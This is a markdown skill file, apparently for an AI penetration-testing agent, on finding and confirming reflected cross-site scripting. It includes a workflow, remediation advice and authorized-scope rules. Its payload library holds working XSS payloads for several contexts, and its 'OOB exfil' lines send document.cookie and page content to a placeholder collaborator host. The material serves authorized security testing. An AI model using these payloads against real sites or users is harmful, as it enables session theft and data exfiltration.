---
skill: reflected-xss
name: Reflected Cross-Site Scripting Testing
version: 1.0.0
category: xss
severity: high
owasp: [A03:2021]
cwe: [CWE-79]
tags: [vapt, xss, reflected, client-side]
inputs: [target, endpoints, parameter, method]
outputs: [findings.json, poc/, evidence/]
---

# Reflected XSS

## Purpose
Detect and confirm XSS where attacker input is reflected in the immediate
response and executed by the victim's browser without server-side storage.

## When to Use
- Any parameter reflected in the response body (search, error, redirect,
  `next=`, `q=`, `lang=`, `callback=`).
- Endpoints returning HTML, SVG, or XML content types.
- Error pages echoing user input.
- 404/redirect pages showing the requested path.
- JSONP callbacks or `Content-Type: text/html` responses.

## Preconditions & Signals
- Parameter value appears verbatim in the response.
- Response is `text/html` or `application/xhtml+xml`.
- Input is not HTML-encoded on output.
- Headers like `Content-Type` and `X-Content-Type-Options` are weak/missing.

## Agent Workflow
1. **Map reflection points** — crawl, parse spec, fuzz for reflected params.
2. **Baseline** — send a unique marker (`xsstest1234`) and locate it in
   the response; record surrounding context (tag, attribute, script, URL).
3. **Context analysis** — determine whether reflection is in:
   - HTML body (between tags)
   - HTML attribute (`value="..."`, `href="..."`)
   - `<script>` block (JS string, JS code)
   - `<style>` block
   - URL/`href`/`src` sink
   - HTML comment
   - JSON response
4. **Context-specific payload** — pick the matching payload from the library.
5. **Confirm execution** — use a headless browser (Playwright/Puppeteer) or
   an OOB callback (`alert` may be blocked). Detect via:
   - `document.domain` exfil to collaborator
   - DOM sink hit logged by instrumented browser
   - `window.__xss` flag set by payload
6. **Encoding/WAF bypass** — if filtered, try encoding, mutation, and parser
   quirks from `16-mutation-xss.md`.
7. **Evidence** — raw request/response, browser console/DOM evidence, screenshot
   if possible, OOB callback log.

## Payload Library

**HTML body**
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<details open ontoggle=alert(1)>
```

**HTML attribute — double-quoted**
```
" onmouseover="alert(1)
" autofocus onfocus="alert(1)
" onclick="alert(1)
```

**HTML attribute — single-quoted**
```
' onmouseover='alert(1)
' autofocus onfocus='alert(1)
```

**HTML attribute — unquoted**
```
x onmouseover=alert(1)
x autofocus onfocus=alert(1)
```

**`href` / `src` sink**
```
javascript:alert(1)
javascript:alert(document.domain)
data:text/html,<script>alert(1)</script>
```

**`<script>` block — string context**
```
';alert(1)//
";alert(1)//
</script><script>alert(1)</script>
```

**`<script>` block — code context**
```
alert(1)
```

**HTML comment**
```
--><script>alert(1)</script>
```

**`<style>` block**
```
</style><script>alert(1)</script>
```

**JSONP callback**
```
foo;alert(1)//
```

**URL / redirect**
```
javascript:alert(1)
//evil.example/%0aalert(1)
```

**OOB exfil (stealthier than alert)**
```html
<img src="https://COLLAB/?c="+document.cookie>
<script>fetch('https://COLLAB/?d='+btoa(document.body.innerHTML))</script>
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Payload executes in headless browser | Reflected XSS confirmed |
| OOB callback received with cookie/DOM | Confirmed |
| `window.__xss` set by payload | Confirmed |
| Response echoes payload unencoded | Reflection point, likely XSS |
| Payload in response but encoded | Not XSS in that context |

## False Positives
- Reflection is HTML-encoded (`&lt;` instead of `<`).
- Context is JSON with `Content-Type: application/json`.
- Payload stripped by server-side filter.
- WAF block page.
- Payload executes only in an iframe sandbox without escape.

## Tooling
`Burp Suite` (Scanner + Repeater), `dalfox`, `XSStrike`, `kxss`,
`Playwright`/`Puppeteer` (headless validation), `interactsh-client`,
`nuclei -t xss`.

## Reporting
Endpoint, parameter, reflection context, payload, browser evidence, impact
(cookie theft, session hijack, phishing, CSRF bypass), CVSS.

## Remediation
- Context-aware output encoding (HTML, attribute, JS, CSS, URL encoders).
- Use auto-escaping templates (React, Jinja2 autoescape, Angular).
- Set `Content-Security-Policy` as defence-in-depth.
- `X-Content-Type-Options: nosniff`.
- Validate/sanitise input with an allowlist.

## Safety & Rules
- Authorized scope only.
- Use `alert(document.domain)` or OOB exfil — never exfiltrate real cookies
  or session tokens of real users.
- Do not store XSS payloads anywhere (that's Stored XSS).
- Use a test browser profile; clear cookies after tests.
- Log every request.

## References
- OWASP: "Cross Site Scripting Prevention Cheat Sheet"
- CWE-79
- PortSwigger: "Cross-site scripting"